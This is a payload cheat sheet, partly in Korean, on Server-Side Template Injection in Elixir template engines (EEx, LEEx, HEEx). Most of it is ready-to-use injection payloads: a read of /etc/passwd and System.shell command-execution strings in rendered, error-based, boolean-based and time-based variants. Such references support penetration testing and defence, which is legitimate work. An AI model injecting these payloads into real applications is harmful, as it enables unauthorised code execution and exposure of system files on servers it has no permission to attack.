# Server Side Template Injection - Elixir

> Server-Side Template Injection (SSTI)은 공격자가 서버 측 템플릿에 악성 코드를 삽입해 서버에서 임의의 명령을 실행할 수 있는 취약점입니다. Elixir에서는 EEx (Embedded Elixir) 같은 템플릿 엔진을 사용할 때, 특히 사용자 입력을 제대로 정제하거나 검증하지 않고 템플릿에 포함할 때 발생할 수 있습니다.

## Summary

- [Templating Libraries](#templating-libraries)
- [Universal Payloads](#universal-payloads)
- [EEx](#eex)
    - [EEx - Basic injections](#eex---basic-injections)
    - [EEx - Retrieve /etc/passwd](#eex---retrieve-etcpasswd)
    - [EEx - Remote Command execution](#eex---remote-command-execution)
- [References](#references)

## Templating Libraries

| Template Name | Payload Format |
|---------------|----------------|
| EEx           | `<%= %>`       |
| LEEx          | `<%= %>`       |
| HEEx          | `<%= %>`       |

## Universal Payloads

Generic code injection payloads work for many Elixir-based template engines, such as EEx, LEEx and HEEx.

기본 설정에서 문자열로부터 템플릿을 렌더링할 수 있는 엔진은 EEx뿐이지만, LEEx나 HEEx를 EEx의 대체 엔진으로 사용할 수도 있습니다.

To use these payloads, wrap them in the appropriate tag.

```erlang
elem(System.shell("id"), 0) # Rendered RCE
[1, 2][elem(System.shell("id"), 0)] # Error-Based RCE
1/((elem(System.shell("id"), 1) == 0)&&1||0) # Boolean-Based RCE
elem(System.shell("id && sleep 5"), 0) # Time-Based RCE
```

## EEx

[Official website](https://hexdocs.pm/eex/1.19.5/EEx.html)
> EEx는 Embedded Elixir의 약자입니다.

### EEx - Basic injections

```erlang
<%= 7 * 7 %>
```

### EEx - Retrieve /etc/passwd

```erlang
<%= File.read!("/etc/passwd") %>
```

### EEx - Remote Command execution

```erlang
<%= elem(System.shell("id"), 0) %> # Rendered RCE
<%= [1, 2][elem(System.shell("id"), 0)] %> # Error-Based RCE
<%= 1/((elem(System.shell("id"), 1) == 0)&&1||0) %> # Boolean-Based RCE
<%= elem(System.shell("id && sleep 5"), 0) %> # Time-Based RCE
```

## References

- [Successful Errors: New Code Injection and SSTI Techniques - Vladislav Korchagin - January 3, 2026](https://github.com/vladko312/Research_Successful_Errors/blob/main/README.md)
